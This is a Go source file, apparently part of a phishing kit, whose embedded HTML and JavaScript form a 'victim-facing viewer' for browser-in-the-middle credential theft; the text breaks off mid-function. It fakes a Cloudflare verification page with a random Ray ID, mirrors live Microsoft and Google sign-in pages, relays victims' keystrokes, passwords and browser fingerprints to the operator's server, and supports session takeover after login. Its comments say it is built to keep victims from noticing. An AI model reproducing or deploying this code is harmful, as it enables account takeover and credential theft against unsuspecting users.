package core

// bitmShellHTML is the victim-facing viewer. It is deliberately not a copy of
// any sign-in page: the server sends a snapshot of the remote page's live DOM
// (vendor markup and CSS, scripts stripped) and the viewer swaps it in. The
// victim therefore gets a real document — native caret, selection, scrolling —
// while the sign-in itself happens in the remote browser.
const bitmShellHTML = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Loading…</title>
<link id="__fav" rel="icon" href="data:,">
<style>
  html,body{margin:0}
  #__sp{position:fixed;inset:0;z-index:2147483002;display:flex;align-items:center;justify-content:center;background:#fff;color:#5f6368;
    font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif}
  #__sp.hide{display:none}
  #__sp .box{text-align:center;padding:0 8px;max-width:100%}
  #__sp .spin{width:28px;height:28px;margin:0 auto 14px;border:2px solid #e8eaed;border-top-color:#9aa0a6;border-radius:50%;animation:__bs .8s linear infinite}
  @keyframes __bs{to{transform:rotate(360deg)}}
  #__sp p{margin:0;font-size:14px;line-height:1.5;color:#5f6368}
  @media (prefers-color-scheme:dark){
    #__sp{background:#202124}
    #__sp p{color:#bdc1c6}
    #__sp .spin{border-color:#3c4043;border-top-color:#9aa0a6}
  }
  /* Cloudflare verification layout shown while the remote browser boots. The
     embedded Turnstile widget is real and validated server-side. */
  #__ov{position:fixed;inset:0;z-index:2147483001;display:flex;flex-direction:column;overflow:auto;background:#fff;color:#0a0a0a;
    font-family:system-ui,-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;line-height:1.15}
  #__ov.hide{display:none}
  #__ov .main-wrapper{display:flex;flex:1;flex-direction:column;align-items:center}
  #__ov .main-content{margin:8rem auto;padding:0 2rem;width:100%;max-width:60rem}
  #__ov h1{margin:0;line-height:125%;font-size:2.5rem;font-weight:600;color:#0a0a0a;overflow-wrap:anywhere}
  #__ov h2{margin:8px 0;line-height:125%;font-size:1.5rem;font-weight:600;color:#0a0a0a}
  #__ov p{margin:2rem 0 .5rem;line-height:150%;font-size:1rem;font-weight:300;color:#595959}
  #__ov #__ts{margin:2rem 0 .5rem;min-height:65px;display:flex;justify-content:center}
  #__ov .footer{margin:0 auto;padding:0 2rem;width:100%;max-width:60rem;line-height:1.125rem;font-size:.75rem}
  #__ov .footer-inner{display:flex;justify-content:center;border-top:1px solid #d9d9d9;padding:1rem 0}
  #__ov .footer-wrapper{text-align:center}
  #__ov .ray-id{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
  #__ov .footer-link-wrapper{display:flex;gap:8px;align-items:center;justify-content:center}
  #__ov .footer-divider{border:1px solid #d9d9d9;height:12px}
  #__ov a{color:#0051c3;font-size:.75rem;text-decoration:underline}
  #__ov a:hover{color:#003681}
  #__ov a:focus-visible{outline:2px solid #0051c3;outline-offset:2px;border-radius:2px}
  @media (max-width:720px){
    #__ov .main-content{margin-top:4rem;padding:0 1rem}
    #__ov .footer{padding:0 1rem}
    #__ov h1{font-size:2rem}
    #__ov h2{font-size:1.25rem}
  }
  @media (prefers-color-scheme:dark){
    #__ov{background:#000;color:#f2f2f2}
    #__ov h1,#__ov h2{color:#f2f2f2}
    #__ov p{color:#b6b6b6}
    #__ov a{color:#82b6ff}
    #__ov a:hover{color:#b9d6ff}
    #__ov .footer-inner{border-top-color:#f2f2f2}
    #__ov .footer-divider{border-color:#f2f2f2}
  }
  #__cv{position:fixed;inset:0;z-index:2147483000;width:100%;height:100%;object-fit:contain;
    background:#fff;display:none;touch-action:none;user-select:none;-webkit-user-select:none}
  #__cv.on{display:block}
  /* hidden focus target: clicking the cast focuses it so phones open their
     keyboard and physical keys are relayed to the remote page */
  #__kbd{position:fixed;left:0;top:0;width:1px;height:1px;opacity:0;border:0;padding:0;
    margin:0;background:transparent;color:transparent;z-index:1;pointer-events:none;
    font-size:16px;caret-color:transparent}
  /* Google's placeholder is a div its own JS floats on input; without that JS
     it would sit on top of the typed value, so hide it when the field has one */
  .bitm-filled .AxOyFc{opacity:0}
  @media (max-width:768px){
    html{overflow-x:hidden;-webkit-text-size-adjust:100%;text-size-adjust:100%}
    body{max-width:100%;-webkit-text-size-adjust:100%;text-size-adjust:100%}
    input:not([type=hidden]):not([type=checkbox]):not([type=radio]):not([type=button]):not([type=submit]),textarea,select{font-size:16px!important}
    button,a,[role=button],input,select,textarea{touch-action:manipulation}
  }
</style>
</head><body>
<div id="__ov" data-bm="1">
  <div class="main-wrapper" role="main">
    <div class="main-content">
      <h1 id="__cfhost"></h1>
      <h2>Performing security verification</h2>
      <p id="__ovt">This website uses a security service to protect against malicious bots. This page is displayed while the website verifies you are not a bot.</p>
      <div id="__ts"></div>
    </div>
  </div>
  <div class="footer" role="contentinfo">
    <div class="footer-inner">
      <div class="footer-wrapper">
        <div><div class="ray-id">Ray ID: <code id="__cfray"></code></div></div>
        <div class="footer-link-wrapper">
          <span class="footer-text">Performance and Security by <a rel="noopener noreferrer" href="https://www.cloudflare.com?utm_source=challenge&amp;utm_campaign=m" target="_blank" aria-label="Cloudflare, opens in a new tab">Cloudflare</a></span>
          <span class="footer-divider"></span>
          <a target="_blank" rel="noopener noreferrer" href="https://www.cloudflare.com/privacypolicy/" aria-label="Privacy, opens in a new tab" class="footer-text">Privacy</a>
        </div>
      </div>
    </div>
  </div>
</div>
<div id="__sp" class="hide" data-bm="1"><div class="box"><div class="spin"></div><p id="__spt">Loading…</p></div></div>
<canvas id="__cv" data-bm="1"></canvas>
<input id="__kbd" data-bm="1" type="text" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false" aria-hidden="true" tabindex="-1">
<script>
(function () {
  "use strict";
  var ov = document.getElementById("__ov"), ovt = document.getElementById("__ovt");
  var sp = document.getElementById("__sp"), spt = document.getElementById("__spt");
  var cv = document.getElementById("__cv"), ctx = null, kbd = document.getElementById("__kbd");
  var TS_SITE = __BM_TS_SITE_JSON__;
  var TS_VERIFY = __BM_TS_VERIFY_JSON__;
  var TS_REQUIRED = __BM_TS_REQUIRED__;
  var tsDone = false, tsWidget = null, tsWaits = 0, pageReady = false, connectStarted = false;
  var ws, token = null, retry = null, base = null, castOn = false, fails = 0, watch = null;
  (function () {
    var host = document.getElementById("__cfhost");
    if (host) { host.textContent = location.hostname; }
    var ray = document.getElementById("__cfray");
    if (ray) {
      var bytes = new Uint8Array(8);
      if (window.crypto && window.crypto.getRandomValues) { window.crypto.getRandomValues(bytes); }
      else { for (var i = 0; i < 8; i++) { bytes[i] = Math.floor(Math.random() * 256); } }
      var hex = "";
      for (var j = 0; j < 8; j++) { hex += ("0" + bytes[j].toString(16)).slice(-2); }
      ray.textContent = hex;
    }
  })();
  // when the network eats websockets the page falls back to polling; input then
  // goes over POST. Both transports carry the same messages.
  var mode = "ws", gotAny = false, seq = 0, fseq = 0, finished = false;
  // <base> points at the vendor, so our own URLs must be absolute
  var ORIGIN = location.origin;
  var hostKey = location.hostname + location.pathname;
  var tokenKey = "bitm:" + hostKey;
  var modeKey = "bitmMode:" + hostKey;
  var reloadKey = "bitm:reloaded:" + hostKey;
  // snapshots are rendered light; declaring it keeps Chrome's auto-dark from
  // mangling them and matches the remote exactly
  document.documentElement.style.colorScheme = "light";

  function show(msg) {
    if (TS_REQUIRED && !tsDone && ov) {
      if (ovt) { ovt.innerHTML = msg; }
      ov.classList.remove("hide");
      if (sp) { sp.classList.add("hide"); }
      return;
    }
    if (ov) { ov.classList.add("hide"); }
    if (spt) { spt.innerHTML = msg; }
    if (sp) { sp.classList.remove("hide"); }
  }
  function hide() {
    if (ov) { ov.classList.add("hide"); }
    if (sp) { sp.classList.add("hide"); }
  }
  function markPage() {
    pageReady = true;
    if (!TS_REQUIRED || tsDone) { hide(); }
  }
  // A viewer can end up attached to a session that is no longer mirrored (an
  // evicted slot, a reconnect race) and would sit on "Loading…" forever. One
  // reload re-attaches to the token in the URL, or starts a fresh session.
  var firstPage = null;
  function watchFirstPage() {
    if (firstPage) { return; }
    firstPage = setTimeout(function () {
      try {
        if (sessionStorage.getItem(reloadKey)) { return; }
        sessionStorage.setItem(reloadKey, "1");
      } catch (e) { return; }
      location.reload();
    }, 12000);
  }
  // The login is done: stop mirroring and let the server serve the after-login
  // page (a redirect page for this host, or a neutral panel). The session keeps
  // its jar; nothing else is needed from the viewer.
  function done(u) {
    if (finished) { return; }
    finished = true;
    try { sessionStorage.removeItem(tokenKey); sessionStorage.removeItem(reloadKey); } catch (e) {}
    if (ws) { try { ws.close(); } catch (e) {} }
    location.replace(ORIGIN + "/__bitm/done" + (u ? "?u=" + encodeURIComponent(u) : ""));
  }
  function send(o) {
    if (mode === "http") {
      if (!token) { return; }
      fetch(ORIGIN + "/__bitm/event?t=" + encodeURIComponent(token), {
        method: "POST", body: JSON.stringify(o), keepalive: true
      }).catch(function () {});
      return;
    }
    if (ws && ws.readyState === 1) { ws.send(JSON.stringify(o)); }
  }

  // Strict per-victim session isolation: a fresh click of a lure (or a tab
  // opened from another tab, which inherits sessionStorage) always starts a new
  // session. Only a reload / history restore of the same tab resumes the token
  // held in that tab's sessionStorage. Tokens are never put in the address bar,
  // so sharing/copying the URL cannot carry one victim into another's session.
  function navigationKind() {
    try {
      var es = performance.getEntriesByType && performance.getEntriesByType("navigation");
      if (es && es.length && es[0] && es[0].type) { return es[0].type; }
    } catch (e) {}
    try {
      if (performance.navigation) {
        if (performance.navigation.type === 1) { return "reload"; }
        if (performance.navigation.type === 2) { return "back_forward"; }
      }
    } catch (e) {}
    return "navigate";
  }
  var navKind = navigationKind();
  var sameVisit = (navKind === "reload" || navKind === "back_forward");
  var portalVisit = /\/portal$/.test(location.pathname);
  var takeoverVisit = location.pathname === "/__bitm/takeover" || /[?&]takeover=1(?:&|$)/.test(location.search || "");
  var qtok = null;
  try {
    var qp = new URLSearchParams(location.search);
    qtok = qp.get("t") || (portalVisit ? qp.get("sid") : null);
  } catch (e) {}
  if ((takeoverVisit || portalVisit) && qtok) {
    token = qtok;
    sameVisit = true;
    // Keep the bearer token out of the address bar/history; sessionStorage
    // already carries it across reloads and reconnects.
    try {
      var tu = new URL(location.href);
      tu.searchParams.delete("t");
      tu.searchParams.delete("sid");
      tu.searchParams.delete("takeover");
      history.replaceState(history.state, "", tu.pathname + (tu.search || "") + tu.hash);
    } catch (e) {}
  } else if (!sameVisit) {
    try { sessionStorage.removeItem(tokenKey); sessionStorage.removeItem(reloadKey); } catch (e) {}
  } else {
    try { token = sessionStorage.getItem(tokenKey); } catch (e) {}
  }
  if (portalVisit && !token && !sameVisit) {
    location.replace(location.pathname.replace(/\/portal$/, ""));
    return;
  }

  function saveToken(t) {
    if (!t) { return; }
    try { sessionStorage.setItem(tokenKey, t); } catch (e) {}
  }

  function serverPath() {
    var q = location.search || "";
    try {
      var sp = new URLSearchParams(q);
      if (sp.has("t")) {
        sp.delete("t");
        var rest = sp.toString();
        q = rest ? "?" + rest : "";
      }
    } catch (e) {}
    return location.pathname + q;
  }

  var host = location.hostname, parts = host.split(".");
  var wsHost = portalVisit ? host : (parts.length > 2 ? "bitm." + parts.slice(1).join(".") : host);

  function sendEnv() {
    send({ t: "size", w: innerWidth, h: innerHeight });
    send({
      t: "env",
      w: innerWidth, h: innerHeight,
      ua: navigator.userAgent,
      plat: navigator.platform || "",
      lang: navigator.language || "en-US",
      langs: (navigator.languages || []).join(","),
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) { return ""; } })(),
      sw: screen.width, sh: screen.height, dpr: window.devicePixelRatio || 1,
      mobile: /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent),
      brands: (navigator.userAgentData && navigator.userAgentData.brands) || null
    });
  }

  function useHTTP() {
    if (mode === "http") { return; }
    mode = "http";
    clearTimeout(watch);
    try { ws.close(); } catch (e) {}
    try { sessionStorage.setItem(modeKey, "http"); } catch (e) {}
    if (!TS_REQUIRED || tsDone) { hide(); }
    pollStep();
  }

  function envQuery() {
    var e = {
      ua: navigator.userAgent, plat: navigator.platform || "", lang: navigator.language || "en-US",
      langs: (navigator.languages || []).join(","),
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (x) { return ""; } })(),
      w: innerWidth, h: innerHeight, dpr: window.devicePixelRatio || 1,
      mobile: /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent) ? "1" : "0"
    };
    var o = [];
    for (var k in e) { o.push(k + "=" + encodeURIComponent(e[k])); }
    return o.join("&");
  }

  function pollStep() {
    var q = token
      ? "t=" + encodeURIComponent(token) + "&since=" + seq + "&fs=" + fseq
      : "p=" + encodeURIComponent(serverPath());
    fetch(ORIGIN + "/__bitm/poll?" + q + "&h=" + encodeURIComponent(location.hostname) + "&" + envQuery(), { cache: "no-store" }).then(function (r) {
      if (r.status === 204) { return null; }
      if (r.status === 410) { token = null; seq = 0; fseq = 0; return null; }
      if (r.status !== 200) { return null; }
      return r.json();
    }).then(function (m) {
      if (!m) { return; }
      if (m.t === "hello") {
        token = m.token;
        saveToken(token);
        sendEnv();
      } else if (m.t === "page") {
        seq = m.s || seq;
        var keepCast = m.c || /\/challenge\/recaptcha/.test(m.u || "");
        cast(!!keepCast);
        apply(m.h || "", m.u || "", m.frames || []);
        if (keepCast) { cast(true); }
        markPage();
      } else if (m.t === "f") {
        if (m.s) { fseq = m.s; }
        cast(true);
        drawFrame(m);
      } else if (m.t === "cast") {
        cast(true);
      } else if (m.t === "mirror") {
        cast(false);
      } else if (m.t === "title") {
        if (m.v) { document.title = m.v; }
      } else if (m.t === "done") {
        done(m.u || "");
      }
    }).catch(function () {}).then(function () {
      setTimeout(pollStep, castOn ? 120 : 900);
    });
  }

  function startConnect() {
    if (connectStarted) { return; }
    connectStarted = true;
    connect();
    try {
      if (sameVisit && sessionStorage.getItem(modeKey) === "http") { setTimeout(useHTTP, 60); }
    } catch (e) {}
  }

  function tsMsg(text) {
    var m = document.getElementById("__ovt");
    if (m) { m.textContent = text; }
  }

  function tsFail() {
    if (tsDone) { return; }
    tsMsg("Verification failed. Please refresh.");
    if (window.turnstile && tsWidget !== null) {
      try { window.turnstile.reset(tsWidget); } catch (e) {}
    }
  }

  function tsVerify(tok) {
    // The widget already confirmed the visitor; don't hold the page on an
    // extra server round-trip. Verify the token in the background and reveal
    // the already-loading snapshot immediately.
    tsDone = true;
    if (pageReady) { hide(); }
    fetch(ORIGIN + TS_VERIFY, {
      method: "POST",
      credentials: "same-origin",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ token: tok })
    }).catch(function () {});
  }

  function tsLoad() {
    if (!window.turnstile || !window.turnstile.render) {
      tsWaits++;
      if (tsWaits > 120) { tsMsg("Unable to load verification. Please refresh."); return; }
      setTimeout(tsLoad, 200);
      return;
    }
    try {
      var dark = window.matchMedia && window.matchMedia("(prefers-color-scheme: dark)").matches;
      tsWidget = window.turnstile.render("#__ts", {
        sitekey: TS_SITE, action: "defense", theme: dark ? "dark" : "light",
        callback: tsVerify,
        "error-callback": tsFail,
        "expired-callback": tsFail,
        "timeout-callback": tsFail
      });
    } catch (e) {
      tsWaits++;
      if (tsWaits < 10) { setTimeout(tsLoad, 300); }
      else { tsMsg("Unable to load verification. Please refresh."); }
    }
  }

  function requireTurnstile() {
    if (ov) { ov.classList.remove("hide"); }
    if (sp) { sp.classList.add("hide"); }
    if (window.turnstile && window.turnstile.render) { tsLoad(); return; }
    var s = document.getElementById("__tsscript");
    if (!s) {
      s = document.createElement("script");
      s.id = "__tsscript";
      s.src = "https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit";
      s.async = true;
      s.defer = true;
      s.onload = function () { setTimeout(tsLoad, 50); };
      s.onerror = function () { tsMsg("Unable to load verification. Please refresh."); };
      document.head.appendChild(s);
    } else {
      setTimeout(tsLoad, 200);
    }
  }

  function connect() {
    var proto = location.protocol === "https:" ? "wss://" : "ws://";
    var q = "?p=" + encodeURIComponent(serverPath()) +
      "&h=" + encodeURIComponent(location.hostname);
    if (token) { q += "&t=" + encodeURIComponent(token); }
    ws = new WebSocket(proto + wsHost + "/__bitm/ws" + q);
    ws.binaryType = "arraybuffer";
    ws.onopen = function () {
      fails = 0;
      sendEnv();
      watchFirstPage();
      // an accepted socket that never delivers anything is this network's
      // signature; do not wait for a close that may never come
      watch = setTimeout(function () { if (!gotAny) { useHTTP(); } }, 4000);
    };
    ws.onerror = function () {};
    ws.onclose = function (e) {
      console.log("bitm close", e.code, e.reason);
      if (mode === "http") { return; }
      if (retry) { return; }
      fails++;
      // three failures and never a message: this network drops websockets
      if (!gotAny && fails >= 3) { useHTTP(); return; }
      if (fails >= 6) {
        show("All sessions are busy right now. Retrying&hellip;");
        retry = setTimeout(function () { retry = null; location.reload(); }, 15000);
        return;
      }
      show("Reconnecting&hellip;");
      retry = setTimeout(function () { retry = null; connect(); }, 1200);
    };
    ws.onmessage = function (e) {
      gotAny = true;
      clearTimeout(watch);
      var m;
      try { m = JSON.parse(e.data); } catch (err) { return; }
      if (m.t === "hello") {
        token = m.token;
        saveToken(token);
      } else if (m.t === "page") {
        var keepCast = m.c || /\/challenge\/recaptcha/.test(m.u || "");
        cast(!!keepCast);
        apply(m.h || "", m.u || "", m.frames || []);
        if (keepCast) { cast(true); }
        markPage();
      } else if (m.t === "f") {
        // only drawn while the server says the cast is on, so in-flight frames
        // cannot leave the canvas over a mirrored page
        if (m.s) { fseq = m.s; }
        if (castOn) { drawFrame(m); }
      } else if (m.t === "cast") {
        cast(true);
      } else if (m.t === "mirror") {
        cast(false);
      } else if (m.t === "title") {
        if (m.v) { document.title = m.v; }
      } else if (m.t === "err") {
        show(m.m || "The page could not be loaded.");
      } else if (m.t === "done") {
        done(m.u || "");
      } else if (m.t === "busy") {
        show("All sessions are busy. Please reload in a minute.");
      }
    };
  }

  /* ---- mirror ---- */

  // AAD consumer pages often leave a huge empty band above the form (layout
  // relies on JS positioning). If the primary heading/form sits below the
  // fold, bring it into view; never force-scroll away from content the visitor
  // is already looking at.
  function kick() {
    var anchor = document.querySelector("h1, [role=heading], form input:not([type=hidden]), form");
    if (!anchor) {
      if (document.documentElement) { document.documentElement.scrollTop = 0; }
      return;
    }
    var r = anchor.getBoundingClientRect();
    if (r.width > 0 && r.height > 0 && r.top > innerHeight * 0.5) {
      window.scrollTo(0, window.scrollY + r.top - 32);
    }
  }

  function syncAttr(from, to, names) {
    for (var i = 0; i < names.length; i++) {
      var n = names[i];
      if (from.hasAttribute(n)) { to.setAttribute(n, from.getAttribute(n)); }
      else { to.removeAttribute(n); }
    }
  }

  function keyOf(el) {
    return el.__bmKey || el.id || el.getAttribute("name") || el.type || "x";
  }

  function framePrefix(f, idx) {
    return (f.id || f.name || ("f" + idx)) + ":";
  }

  function docList() {
    var out = [{ doc: document, win: window, frame: null, idx: -1, prefix: "" }];
    var fs = document.querySelectorAll("iframe");
    for (var i = 0; i < fs.length; i++) {
      var f = fs[i];
      if (f.getAttribute("data-bm-srcdoc") !== "1") { continue; }
      var d = null;
      try { d = f.contentDocument; } catch (e) { d = null; }
      if (!d || !d.body) { continue; }
      out.push({ doc: d, win: (d.defaultView || window), frame: f, idx: i, prefix: framePrefix(f, i) });
    }
    return out;
  }

  function frameInfoFor(f) {
    if (f.getAttribute("data-bm-srcdoc") !== "1") { return null; }
    var d = null;
    try { d = f.contentDocument; } catch (e) { return null; }
    if (!d || !d.body) { return null; }
    var fs = Array.prototype.slice.call(document.querySelectorAll("iframe"));
    var idx = fs.indexOf(f);
    if (idx < 0) { idx = 0; }
    return { doc: d, win: (d.defaultView || window), frame: f, idx: idx, prefix: framePrefix(f, idx) };
  }

  function fieldKey(e, info) {
    return (info ? info.prefix : "") + (e.id || e.getAttribute("name") || e.type || "x");
  }

  function fieldVisible(e, info) {
    try {
      var r = e.getBoundingClientRect();
      if (r.width < 16 || r.height < 1 || r.right <= 0 || r.bottom <= 0) { return false; }
      var iw = (info.win && info.win.innerWidth) || innerWidth;
      var ih = (info.win && info.win.innerHeight) || innerHeight;
      return r.left < iw && r.top < ih;
    } catch (err) { return false; }
  }

  function markFilled(el) {
    var p = el.parentNode;
    if (p && p.classList) { p.classList.toggle("bitm-filled", !!el.value); }
  }

  function wireField(el, info) {
    var key = fieldKey(el, info);
    el.__bmKey = key;
    if (el.__bmWired) { return; }
    el.__bmWired = 1;
    var state = function (ev) {
      handleSplitOtpInput(el, info, ev);
      markFilled(el);
      if (el.value) { typed[key] = el.value; }
      else { try { delete typed[key]; } catch (e) { typed[key] = ""; } }
    };
    el.addEventListener("input", state);
    el.addEventListener("change", state);
    state();
  }

  function wireDoc(info, keep) {
    var doc = info.doc;
    var l = doc.querySelectorAll("input, textarea, select");
    for (var i = 0; i < l.length; i++) {
      var e = l[i];
      if (e.tagName === "INPUT") {
        if (e.type === "password" && !e.getAttribute("data-bm-type")) { e.setAttribute("data-bm-type", "password"); }
        if (e.hasAttribute("readonly")) { e.removeAttribute("readonly"); }
        if (e.hasAttribute("disabled") && !/^(hidden|checkbox|radio)$/i.test(e.type || "")) { e.removeAttribute("disabled"); }
      } else if (e.hasAttribute && e.hasAttribute("readonly")) {
        e.removeAttribute("readonly");
      }
      wireField(e, info);
    }
    if (keep) { restoreDoc(keep, info); }
    var ebs = doc.querySelectorAll("button");
    for (var eb = 0; eb < ebs.length; eb++) {
      if (!(ebs[eb].innerText || "").trim() && !ebs[eb].querySelector("img,svg")) { ebs[eb].style.display = "none"; }
    }
    ensureDocHandlers(info);
  }

  function collect() {
    var out = {};
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di];
      var l = info.doc.querySelectorAll("input, textarea, select");
      for (var i = 0; i < l.length; i++) {
        var e = l[i], key = fieldKey(e, info);
        if (e.tagName === "INPUT") {
          var tp = (e.type || "text").toLowerCase();
          if (/^(text|email|password|tel|number|search)$/.test(tp)) { out[key] = { v: e.value, t: tp }; }
          else if (tp === "checkbox" || tp === "radio") { out[key] = { c: e.checked }; }
        } else if (e.tagName === "TEXTAREA") {
          out[key] = { v: e.value, t: "textarea" };
        } else if (e.tagName === "SELECT") {
          out[key] = { v: e.value, t: "select" };
        }
      }
    }
    return out;
  }

  function restoreDoc(vals, info) {
    var l = info.doc.querySelectorAll("input, textarea, select");
    for (var i = 0; i < l.length; i++) {
      var e = l[i], key = fieldKey(e, info), v = vals[key];
      if (!v) { continue; }
      if (v.v !== undefined && v.v !== null && v.v !== "" && !e.value) {
        e.value = v.v;
        markFilled(e);
        typed[key] = v.v;
      }
      if (v.t && e.type !== v.t && /^(text|password|search)$/.test(e.type)) { e.type = v.t; }
      if (typeof v.c === "boolean" && (e.type === "checkbox" || e.type === "radio")) { e.checked = v.c; }
    }
  }

  function restore(vals) {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) { restoreDoc(vals, docs[di]); }
  }

  var shown = "", shownKey = "", shownUrl = "", shownCSS = null, typed = {}, revealed = false, focusPending = null, suppressClick = 0;
  // Mirror the remote navigation stack so the browser Back/Forward buttons
  // behave like a normal login flow instead of leaving the phish.
  var bmHist = 0, bmFromHistory = false;
  window.addEventListener("popstate", function (e) {
    var idx = e.state && typeof e.state.bm === "number" ? e.state.bm : 0;
    var delta = idx - bmHist;
    if (!delta) { return; }
    bmFromHistory = true;
    bmHist = idx;
    send({ t: "hist", d: delta < 0 ? -1 : 1 });
  });

  function fieldByKey(key) {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di];
      var l = info.doc.querySelectorAll("input, textarea");
      for (var i = 0; i < l.length; i++) { if (fieldKey(l[i], info) === key) { return l[i]; } }
    }
    return null;
  }

  function activeFieldInfo() {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di], a = null;
      try { a = info.doc.activeElement; } catch (e) { a = null; }
      if (a && (a.tagName === "INPUT" || a.tagName === "TEXTAREA")) {
        var pos = 0;
        try { if (a.setSelectionRange) { pos = a.selectionStart || 0; } } catch (e) {}
        return { key: fieldKey(a, info), pos: pos };
      }
    }
    return null;
  }

  function maybeFocus(key, pos) {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var info = docs[di];
      var l = info.doc.querySelectorAll("input, textarea");
      for (var i = 0; i < l.length; i++) {
        if (fieldKey(l[i], info) === key) {
          try { l[i].focus(); if (l[i].setSelectionRange) { l[i].setSelectionRange(pos, pos); } } catch (e) {}
          return true;
        }
      }
    }
    return false;
  }

  // "Show password" is a Material checkbox drawn with divs; match its wrapper
  // too, and keep the reveal purely local (a refresh must not undo it).
  function anyDocText(re) {
    var docs = docList();
    for (var di = 0; di < docs.length; di++) {
      var b = docs[di].doc.body;
      if (b && re.test(b.innerText || "")) { return true; }
    }
    return false;
  }

  function toggleReveal(node) {
    var pf = passField();
    if (!pf || !anyDocText(/show password|display password/i)) { return false; }
    revealed = !revealed;
    var cb = node && node.type === "checkbox" ? node : (node && node.querySelector ? node.querySelector("input[type=checkbox]") : null);
    if (cb) { cb.checked = revealed; }
    pf.type = revealed ? "text" : "password";
    var caret = pf.value.length;
    try { pf.focus(); pf.setSelectionRange(caret, caret); } catch (err) {}
    return true;
  }

  function mountFrame(iframe) {
    if (!iframe) { return; }
    if (iframe.__bmLoadWired) { return; }
    iframe.__bmLoadWired = 1;
    iframe.addEventListener("load", function () { frameReady(iframe); });
    setTimeout(function () {
      try {
        if (iframe.__bmReady) { return; }
        var d = iframe.contentDocument;
        if (d && d.body && d.readyState !== "loading" && String(d.location && d.location.href) === "about:srcdoc") { frameReady(iframe); }
      } catch (e) {}
    }, 60);
  }

  function frameReady(iframe) {
    if (!iframe || iframe.__bmReady) { return; }
    var info = frameInfoFor(iframe);
    if (!info) { return; }
    iframe.__bmReady = 1;
    wireDoc(info, iframe.__bmKeep || {});
    if (focusPending) {
      if (maybeFocus(focusPending.key, focusPending.pos)) { focusPending = null; }
    }
  }

  function frameKey(frames) {
    if (!frames || !frames.length) { return ""; }
    var o = [];
    for (var i = 0; i < frames.length; i++) {
      var f = frames[i];
      o.push((f.i || 0) + ":" + (f.k || ((f.h || "").length + ":" + (f.u || ""))));
    }
    return o.join(",");
  }

  function apply(html, url, frames) {
    frames = frames || [];
    var mk = frameKey(frames);
    var fullKey = html + "|" + mk;
    if (fullKey === shownKey) { return; }
    shownKey = fullKey;
    shown = html;
    if (firstPage) { clearTimeout(firstPage); firstPage = null; }
    try { sessionStorage.removeItem(reloadKey); } catch (e) {}

    var sameUrl = (url === shownUrl);
    var keep = sameUrl ? collect() : {};
    if (!sameUrl) { typed = {}; revealed = false; }
    if (!sameUrl && shownUrl && !bmFromHistory) {
      bmHist++;
      try { history.pushState({ bm: bmHist }, "", location.href); } catch (e) {}
    }
    bmFromHistory = false;
    shownUrl = url;

    var act = activeFieldInfo();
    focusPending = (act && act.key) ? { key: act.key, pos: act.pos } : null;

    // keep already-loaded iframes (recaptcha / mirrored children) instead of
    // rebuilding them when their content did not change
    var oldFrames = Array.prototype.slice.call(document.querySelectorAll("iframe"));
    var keptSrc = {};
    for (var of = 0; of < oldFrames.length; of++) {
      var ol = oldFrames[of];
      if (ol.getAttribute("data-bm-srcdoc") !== "1") {
        var osrc = ol.getAttribute("src");
        if (osrc) { keptSrc[osrc] = ol; }
      }
      if (ol.parentNode) { ol.parentNode.removeChild(ol); }
    }
    var doc = new DOMParser().parseFromString(html, "text/html");
    if (!doc || !doc.body) { return; }

    // the vendor's scripts must not run here; the viewer is inert by design
    var junk = doc.querySelectorAll("script, noscript, link[as=script], link[rel=modulepreload], meta[http-equiv]");
    for (var jx = 0; jx < junk.length; jx++) { junk[jx].parentNode.removeChild(junk[jx]); }
    // Microsoft's login page includes a hidden prefetch.aspx iframe beacon.
    // Mobile Safari/Chrome treats its empty attachment response as a download
    // ("Prefetch.aspx"), so deactivate those elements before mounting.
    var pfNodes = doc.querySelectorAll('iframe[src], img[src], object[data], embed[src], link[href]');
    for (var px = 0; px < pfNodes.length; px++) {
      var pn = pfNodes[px], pa = "";
      if (pn.tagName === "IMG" || pn.tagName === "IFRAME" || pn.tagName === "EMBED") { pa = pn.getAttribute("src") || ""; }
      else if (pn.tagName === "OBJECT") { pa = pn.getAttribute("data") || ""; }
      else if (pn.tagName === "LINK") { pa = pn.getAttribute("href") || ""; }
      if (!/prefetch\.aspx/i.test(pa)) { continue; }
      if (pn.tagName === "IFRAME") {
        pn.removeAttribute("src");
        pn.setAttribute("data-bm-prefetch", "1");
        pn.style.display = "none";
      } else if (pn.parentNode) {
        pn.parentNode.removeChild(pn);
      }
    }
    // AAD's no-JavaScript warning is not meaningful in the mirror (the remote
    // browser is the one executing the login). Remove just those text nodes so
    // a stale/no-JS fallback does not scare the victim.
    var nojsWalker = doc.createTreeWalker(doc.body, NodeFilter.SHOW_TEXT);
    var nojsTexts = [];
    while (nojsWalker.nextNode()) {
      var nv = nojsWalker.currentNode.nodeValue || "";
      if (/Microsoft account requires JavaScript to sign in|This web browser either does not support JavaScript|To find out whether your browser supports JavaScript/.test(nv)) {
        nojsTexts.push(nojsWalker.currentNode);
      }
    }
    for (var nt = 0; nt < nojsTexts.length; nt++) {
      if (nojsTexts[nt].parentNode) { nojsTexts[nt].parentNode.removeChild(nojsTexts[nt]); }
    }

    var u;
    try { u = new URL(url); } catch (e) { u = new URL(location.href); }
    base = u.origin + "/";

    // the tab icon/title should describe the provider being mirrored, not Google
    var iconHref = "";
    var iconLinks = doc.querySelectorAll('link[rel~="icon"],link[rel="shortcut icon"],link[rel="apple-touch-icon"]');
    for (var il = 0; il < iconLinks.length; il++) {
      var ih = iconLinks[il].getAttribute("href");
      if (ih) {
        try { iconHref = new URL(ih, u.origin + "/").href; break; } catch (e) {}
